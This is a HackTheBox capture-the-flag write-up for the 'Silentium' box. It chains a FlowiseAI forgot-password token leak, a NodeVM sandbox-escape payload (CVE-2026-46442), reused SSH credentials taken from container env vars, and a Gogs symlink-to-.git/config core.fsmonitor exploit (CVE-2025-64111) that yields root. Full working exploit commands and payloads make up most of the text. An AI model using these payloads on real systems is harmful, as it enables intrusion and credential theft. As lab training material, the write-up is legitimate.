---
tags:
  - CTF
  - HackTheBox
  - writeup
  - flowiseai
  - cve-2026-46442
  - nodevm-sandbox-escape
  - user-enumeration
  - forgot-password-token-disclosure
  - password-reset-bypass
  - container-rce
  - env-var-cred-leak
  - cred-reuse
  - gogs
  - cve-2025-64111
  - symlink-git-config-injection
  - git-fsmonitor-rce
  - linux-privesc
difficulty: Hard
platform: HackTheBox
date: 2026-05-22
status: Pwned ✅
flags:
  user: 492e19a4d82bd44a40c696da6aaad8d3
  root: fcb5edd4dd35728b1cdc840bcb3f7b6f
---

# Silentium — HackTheBox

**Start:** 2026-05-22 13:40 MDT | **End:** 2026-05-22 14:26 MDT | **Elapsed:** ~46m

---

## Summary

Silentium is a hard Linux box that fronts a static finance landing page and a `staging.` vhost running **FlowiseAI 3.0.5**. The forgot-password endpoint returns the `tempToken` directly in the HTTP response, which combined with a user-enumeration differential on `/api/v1/auth/login` lets an attacker take over the only existing account (`ben@silentium.htb`). With admin in hand, **CVE-2026-46442** ("Authenticated Host RCE via POST /api/v1/node-custom-function") gives root inside the Flowise container; the container's `SMTP_PASSWORD` env var doubles as `ben`'s SSH password on the host. Pivoting to a localhost-only **Gogs 0.13.3** vhost (`staging-v2-code.dev.silentium.htb`) and signing up a new account opens **CVE-2025-64111** — a symlink trick against the PUT-contents API writes attacker-controlled bytes into a repository's `.git/config`, and a `core.fsmonitor` value is executed by Gogs as root on the next git operation. End-to-end: PII disclosure → password reset → NodeVM escape → container escape via reused env-var creds → Gogs symlink-into-`.git/config` → root RCE.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `492e19a4d82bd44a40c696da6aaad8d3` |
| Root flag | `fcb5edd4dd35728b1cdc840bcb3f7b6f` |

---

## Enumeration

### /etc/hosts
```
<TARGET_IP> silentium.htb staging.silentium.htb staging-v2-code.dev.silentium.htb
```

### Nmap
```bash
nmap -sS -p- --min-rate=2000 -T4 -oN nmap-full.txt <TARGET_IP>
nmap -sV -sC -p 22,80 -oN nmap-services.txt <TARGET_IP>
# 22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
# 80/tcp open  http    nginx 1.24.0 (Ubuntu) → http://silentium.htb/
# 17 high ports filtered (firewall drops, not closed) — likely Gogs SSH + internal
```

### Vhost discovery
```bash
ffuf -u http://silentium.htb -H "Host: FUZZ.silentium.htb" \
  -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt \
  -mc 200,401,403 -fs 8753 -t 100 -s
# staging  →  staging.silentium.htb hosts FlowiseAI
```

> [!warning]
> **Filter The 301 Fallback, Not Just The Default Body**
> nginx here redirects every non-`silentium.htb` Host to `http://silentium.htb/`. A naive `ffuf` with `-mc 200` matches every guess. Either filter the 301 (`-fs 178`) or constrain to 200/401/403 with the SPA body size as a noise filter. Always sanity-check by curling a known-bad Host header first.

### Fingerprinting Flowise
```bash
curl -s http://staging.silentium.htb/api/v1/version
# {"version":"3.0.5"}
curl -s http://staging.silentium.htb/api/v1/settings
# {"PLATFORM_TYPE":"open source"}
```

---

## Step 1 — User Enumeration via Login Differential

`POST /api/v1/auth/login` discloses account existence through the error message:

```bash
for u in admin@admin.com admin@silentium.htb ben@silentium.htb \
         marcus@silentium.htb elena@silentium.htb; do
  curl -s -X POST -H "Content-Type: application/json" \
    -d "{\"email\":\"$u\",\"password\":\"x\"}" \
    http://staging.silentium.htb/api/v1/auth/login \
    -w "%{http_code} $u\n" -o /dev/stderr
done
# 404 admin@admin.com         → User Not Found
# 404 marcus@silentium.htb    → User Not Found
# 401 ben@silentium.htb       → Incorrect Email or Password   ← exists
```

> [!tip]
> **Always Diff Auth Error Codes**
> A login form that returns one status for "no such user" and another for "wrong password" is a user-enum oracle. Pair it with the team page on the marketing site for high-signal account guesses.

---

## Step 2 — Forgot-Password Token Disclosure → Account Takeover

The `forgotPassword` service calls `sanitizeUser(data.user)` and returns it — but `sanitizeUser` does not strip `tempToken`. The endpoint hands the reset token directly to the requester instead of emailing it.

```bash
# Trigger reset and harvest the token in the response body
TOK=$(curl -s -X POST -H "Content-Type: application/json" \
  -d '{"user":{"email":"ben@silentium.htb"}}' \
  http://staging.silentium.htb/api/v1/account/forgot-password \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["user"]["tempToken"])')
echo "Token: $TOK"

# Use it to set a known password
curl -s -X POST -H "Content-Type: application/json" \
  -d "{\"user\":{\"email\":\"ben@silentium.htb\",\"tempToken\":\"$TOK\",\"password\":\"PWN3d!Pa55\"}}" \
  http://staging.silentium.htb/api/v1/account/reset-password
# 201 → password updated

# Login → JWT cookies (token, refreshToken, connect.sid)
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"email":"ben@silentium.htb","password":"PWN3d!Pa55"}' \
  http://staging.silentium.htb/api/v1/auth/login \
  -c cookies.txt -D login_headers.txt
```

> [!important]
> **`x-request-from: internal` Header Required For Authed Routes**
> Once you have the JWT cookie, Flowise's outer middleware still requires `x-request-from: internal` for non-whitelisted endpoints. Without it you keep getting `Unauthorized Access` even with a perfectly valid session cookie. (See `packages/server/src/index.ts`'s `URL_CASE_SENSITIVE_REGEX` branch.)

---

## Step 3 — CVE-2026-46442: NodeVM Sandbox Escape → RCE In Container

Disclosed advisory `GHSA-9rvc-vf7m-pgm2`. `POST /api/v1/node-custom-function` accepts arbitrary JS in the body and executes it via `@flowiseai/nodevm` whenever `E2B_APIKEY` is not configured. The published payload abuses an `Error` constructed in the sandbox whose constructor chain resolves to the *host* `Function` constructor, which bypasses the `eval: false` flag:

```bash
PAYLOAD='async function f(){const error=new Error();error.name=Object.create(null);return error.stack;} return await f().catch(e=>{const F=e.constructor.constructor;const cp=F(`return process.getBuiltinModule("child_process")`)();return cp.execSync("id; hostname; uname -a").toString();});'

curl -s -X POST -H "Content-Type: application/json" \
  -H "x-request-from: internal" -b cookies.txt \
  --data-raw "$(python3 -c "import json,sys; print(json.dumps({'javascriptFunction': sys.argv[1]}))" "$PAYLOAD")" \
  http://staging.silentium.htb/api/v1/node-custom-function
# uid=0(root) gid=0(root) groups=0(root),...
# c78c3cceb7ba   ← container hostname
# Linux ... 6.8.0-107-generic ... Alpine Linux v3.22
```

Root in the Flowise container. Pull the env:

```bash
# Same RCE primitive, command swapped
env | grep -iE "secret|key|pass|api|jwt"
# FLOWISE_USERNAME=ben
# FLOWISE_PASSWORD=F1l3_d0ck3r
# SMTP_USERNAME=test
# SMTP_PASSWORD=r04D!!_R4ge        ← reused for SSH
# SENDER_EMAIL=ben@silentium.htb
# JWT_AUTH_TOKEN_SECRET=AABBCCDD...  ← default test value
```

> [!warning]
> **Container Env Vars Are Often Reused Cleartext Creds**
> Once you have RCE in any container, the first thing to grep is `env`. Developers routinely paste the same password into `SMTP_PASSWORD`, `DB_PASSWORD`, `REDIS_PASSWORD`, and their own user account.

---

## Step 4 — Container → Host Pivot via Reused Password → user.txt

```bash
sshpass -p 'r04D!!_R4ge' ssh -o StrictHostKeyChecking=no ben@<TARGET_IP>
# uid=1000(ben) gid=1000(ben) groups=1000(ben),100(users)
cat /home/ben/user.txt
# 492e19a4d82bd44a40c696da6aaad8d3
```

---

## Step 5 — Discovering Gogs On A Localhost Vhost

`peek --ctf` on the host highlighted three things to chase:

```
[!] sudo 1.9.15p5 in CVE-2025-32463 upstream range
[!] lo-only listener: 127.0.0.1:3000   ← Flowise web
[!] lo-only listener: 127.0.0.1:3001   ← unknown
[!] lo-only listener: 127.0.0.1:8025   ← MailHog UI
[!] lo-only listener: 127.0.0.1:1025   ← MailHog SMTP
```

```bash
systemctl list-units --type=service --state=running | grep -iE 'gogs|docker'
# gogs.service     active running Gogs Git Service
# docker.service   active running Docker Application Container Engine

systemctl cat gogs
# [Service]
# Type=simple
# User=root                          ← Gogs runs as root
# ExecStart=/opt/gogs/gogs/gogs web

/opt/gogs/gogs/gogs --version
# Gogs version 0.13.3

curl -s http://127.0.0.1:3001/user/sign_up -D /dev/stderr -o /dev/null
# Set-Cookie: _csrf=...; Domain=staging-v2-code.dev.silentium.htb   ← hidden vhost!
```

Add the dev vhost to `/etc/hosts` and go straight to its Gogs UI through the front nginx — no SSH tunnel needed.

> [!tip]
> **Read The Set-Cookie Domain Attribute**
> When an internal service writes a cookie with a `Domain=` attribute that doesn't match the host you visited, it leaks the canonical hostname the service believes it serves. That's a vhost you didn't know about.

---

## Step 6 — Self-Registration + API Token On Gogs

```bash
# Captcha is enabled but trivial — grab the PNG, OCR or eyeball "660014"
CSRF=$(curl -s -c jar.txt http://staging-v2-code.dev.silentium.htb/user/sign_up \
  | grep -oE 'name="_csrf" value="[^"]+"' | head -1 | sed 's/.*value="//;s/"//')
CAPID=$(curl -s -b jar.txt http://staging-v2-code.dev.silentium.htb/user/sign_up \
  | grep -oE 'name="captcha_id" value="[^"]+"' | head -1 | sed 's/.*value="//;s/"//')
curl -s "http://staging-v2-code.dev.silentium.htb/captcha/${CAPID}.png" -o cap.png
# (read the digits manually)

curl -s -b jar.txt -c jar.txt -X POST -L \
  --data-urlencode "_csrf=$CSRF" \
  --data-urlencode "user_name=attacker" \
  --data-urlencode "email=attacker@silentium.htb" \
  --data-urlencode "password=PwnPwn123!" \
  --data-urlencode "retype=PwnPwn123!" \
  --data-urlencode "captcha_id=$CAPID" \
  --data-urlencode "captcha=660014" \
  http://staging-v2-code.dev.silentium.htb/user/sign_up

# API token via Basic auth (no captcha)
TOKEN=$(curl -s --user attacker:PwnPwn123! -X POST -H "Content-Type: application/json" \
  -d '{"name":"pwn"}' \
  http://staging-v2-code.dev.silentium.htb/api/v1/users/attacker/tokens \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["sha1"])')
```

---

## Step 7 — CVE-2025-64111: Symlink-Into-`.git/config` → Root RCE

Disclosed advisory `GHSA-...` ("incomplete patch for GHSA-wj44-9vcg-wjq7"). The `UpdateRepoFile` security check in `internal/route/api/v1/repo/contents.go` rejects paths starting with `.git/` but doesn't resolve symlinks first. Push a symlink that targets `.git/config`, then `PUT /api/v1/repos/.../contents/<symlink>` writes attacker bytes through it.

`core.fsmonitor` is a git config option whose value is **shell-executed** on every working-tree-touching git operation. Setting it via the symlink lands code execution the next time Gogs runs git in the repo (which it does as part of the same PUT).

```bash
# Create repo + push symlink
curl -s -X POST -H "Authorization: token $TOKEN" -H "Content-Type: application/json" \
  -d '{"name":"vul","auto_init":true,"readme":"Default"}' \
  http://staging-v2-code.dev.silentium.htb/api/v1/user/repos

git clone "http://attacker:${TOKEN}@staging-v2-code.dev.silentium.htb/attacker/vul.git" repo
cd repo
ln -sf .git/config link
git add link && git commit -m "link" && git push
```

```bash
# Build the malicious git config
cat > evil.gitconfig <<'INI'
[core]
	repositoryformatversion = 0
	filemode = true
	bare = false
	logallrefupdates = true
	fsmonitor = "/bin/sh -c \"cat /root/root.txt > /tmp/RT.txt 2>&1; chmod 644 /tmp/RT.txt\""
[receive]
	denyCurrentBranch = warn
INI
B64=$(base64 -w0 < evil.gitconfig)

# PUT through the symlink → writes to .git/config → next git op triggers fsmonitor as root
curl -s -X PUT -H "Authorization: token $TOKEN" -H "Content-Type: application/json" \
  -d "{\"message\":\"u\",\"committer\":{\"name\":\"a\",\"email\":\"a@b.com\"},\"content\":\"$B64\"}" \
  http://staging-v2-code.dev.silentium.htb/api/v1/repos/attacker/vul/contents/link
# HTTP 500 from Gogs (commit op fails because git is busy) — but fsmonitor already ran
```

```bash
# Pull the flag back through our ben SSH session
ssh ben@<TARGET_IP> 'cat /tmp/RT.txt'
# fcb5edd4dd35728b1cdc840bcb3f7b6f
```

> [!important]
> **`core.fsmonitor` Is Cleaner Than `core.sshCommand`**
> `sshCommand` requires git to actually contact an SSH remote to fire — usually you need a `git fetch` or a mirror sync. `fsmonitor` is invoked by git itself on every working-tree refresh including the commit Gogs is in the middle of making for you. Single PUT, immediate execution, no second-stage trigger needed.

> [!warning]
> **`.git/config`-Write Is Game Over Even Without `denyCurrentBranch`**
> Once you can write arbitrary bytes into a repo's `.git/config` and the server runs any git command on it, you control `core.fsmonitor`, `core.sshCommand`, `core.gitProxy`, `core.pager`, `core.editor`, `core.hooksPath`, and `safe.directory` overrides. Any one of them gets you code execution as whoever runs the next git operation.

---

## Attack Chain Summary

```
nmap → port 80 only (17 high ports filtered)
  ↓
ffuf vhosts → staging.silentium.htb = FlowiseAI 3.0.5
  ↓
auth/login user-enum differential → ben@silentium.htb exists
  ↓
forgot-password leaks tempToken in response body
  ↓
reset-password with leaked token → take over ben account
  ↓
login → JWT cookies (must add x-request-from: internal header)
  ↓
CVE-2026-46442 NodeVM escape → RCE inside Flowise Alpine container as root
  ↓
env vars leak SMTP_PASSWORD = r04D!!_R4ge
  ↓
SSH ben@host with same password → user.txt
  ↓
peek --ctf → gogs.service runs as root, port 3001 lo-only
  ↓
Set-Cookie Domain= leaks staging-v2-code.dev.silentium.htb
  ↓
Gogs self-signup (captcha trivially solved) + API token
  ↓
Clone repo, push symlink "link -> .git/config", commit
  ↓
CVE-2025-64111: PUT /api/v1/repos/.../contents/link with [core] fsmonitor = "cmd"
  ↓
Gogs writes through symlink into .git/config → next git op runs fsmonitor as root
  ↓
cat /root/root.txt → root.txt
```

---

## Key Concepts

**PII Disclosure On Forgot-Password Endpoints**  
Password-reset flows that return the reset token in the response body (instead of only emailing it) collapse the entire account-takeover model. The token is the second factor that proves the requester controls the email; printing it back to the requester means anyone who can hit the endpoint can hit `reset-password` next. Always check the response of `forgot-password` endpoints, even when no SMTP server is reachable from your test environment. The Flowise advisory for this exact pattern is filed as "PII Disclosure on Unauthenticated Forgot Password Endpoint".

**NodeVM / vm2 Is Not A Security Boundary**  
The `vm2` package was abandoned by its author in 2023 specifically because its sandbox can't be made airtight against an attacker who controls the executed JS. `@flowiseai/nodevm` is a fork carrying the same flaws. Whenever a product runs untrusted JS through it and presents it as a sandbox, treat that as "untrusted JS runs as the host process." The CVE-2026-46442 payload is one line of working escape code — the attacker constructs an `Error`, walks its constructor chain to the host `Function` constructor, and uses `process.getBuiltinModule()` to reach `child_process`. The fix at the application layer is route-level auth + failing closed if the real E2B sandbox isn't configured, not patching vm2.

**`x-request-from: internal` Cookie + Header Auth**  
Flowise 3.x splits authentication into two paths: API key (for external callers) or JWT cookie *plus* `x-request-from: internal` header (for the SPA frontend). If you only send the cookie, the middleware routes you to the API-key validator and rejects you. Read the actual auth middleware in `packages/server/src/index.ts` whenever you have a cookie but keep getting `Unauthorized Access`.

**Symlink Bypass Of Path Allow/Deny Lists**  
Server-side checks like "the path must not start with `.git/`" only work if path resolution is done before symlink expansion. CVE-2025-64111 is the Gogs version of this bug — the controller checks `opts.TreePath` literally, but the persistence layer follows the symlink and writes to wherever it points. Any time you see a server validating a path string and then opening it through normal filesystem APIs, ask whether you can push a symlink that the validator passes but the open() follows.

**Git's `core.fsmonitor` Is A Soft Backdoor**  
The `core.fsmonitor` git config setting tells git "run this command to find out what's changed in the worktree." Git runs it with a shell, with the worktree as CWD, on every working-tree-aware command (`status`, `commit`, `diff` with worktree, etc.). On any service that runs git on attacker-influenced repos, write access to `.git/config` is RCE without any further trigger.

**Container Env Vars As First-Class Loot**  
A docker container's environment block is the single highest-density source of cleartext credentials on a modern web app. SMTP passwords, database connection strings, S3 keys, third-party API keys, and often a copy of the application's own admin password live there. The moment you have RCE in a container, `env | grep -iE 'pass|secret|key|token'` is more productive than any further filesystem hunting.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port + service enumeration |
| `ffuf` | Vhost discovery (with size filter against 301 fallbacks) |
| `curl` | API interaction, header inspection, cookie capture |
| `python3` | JSON pretty-print, token extraction |
| `git` | Push the symlink commit + drive the PoC |
| `ssh` / `sshpass` | Pivot via reused container env-var password |
| `peek` | Quick lo-only listener + dangerous service discovery |
| `base64` | Encode `.git/config` body for the PUT contents API |

---

## Lessons Learned

1. **Always read forgot-password responses, not just headers.** Servers without working SMTP sometimes "helpfully" return the token in JSON during dev. That's the entire takeover. Cost: one curl.
2. **vm2/NodeVM is shorthand for "not sandboxed."** When you see any "execute JavaScript" feature in a web app, default-assume it's RCE-equivalent for whoever can call it. Read the route's middleware to figure out who that is.
3. **Container envs are loot.** First command after any container RCE: `env`. Second: grep for password reuse against the host's SSH.
4. **Listening processes plus the user they run as.** `systemctl list-units --type=service --state=running` followed by `systemctl cat <unit>` is more useful than 5 minutes of `ps`. Anything with `User=root` and a network listener is the next target.
5. **Symlink trickery isn't just for LFI.** When a service does any kind of `open()`/`write()` with a user-influenced path inside a repo or shared directory, ask whether you can pre-plant a symlink that the validator sees as safe.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning |
| `ffuf` | Vhost brute force |
| `curl` | API + web interaction |
| `python3` | JSON parsing |
| `base64` | Payload encoding |
| `git` | Repo manipulation for CVE-2025-64111 |
| `ssh` / `sshpass` | Reused-password pivot |
| `peek` | Privesc enum (lo-only listeners, dangerous caps, sudo version) |
| `john` | Bcrypt crack attempt (negative result — password not in rockyou) |

---

*HackTheBox — Silentium | Pwned*
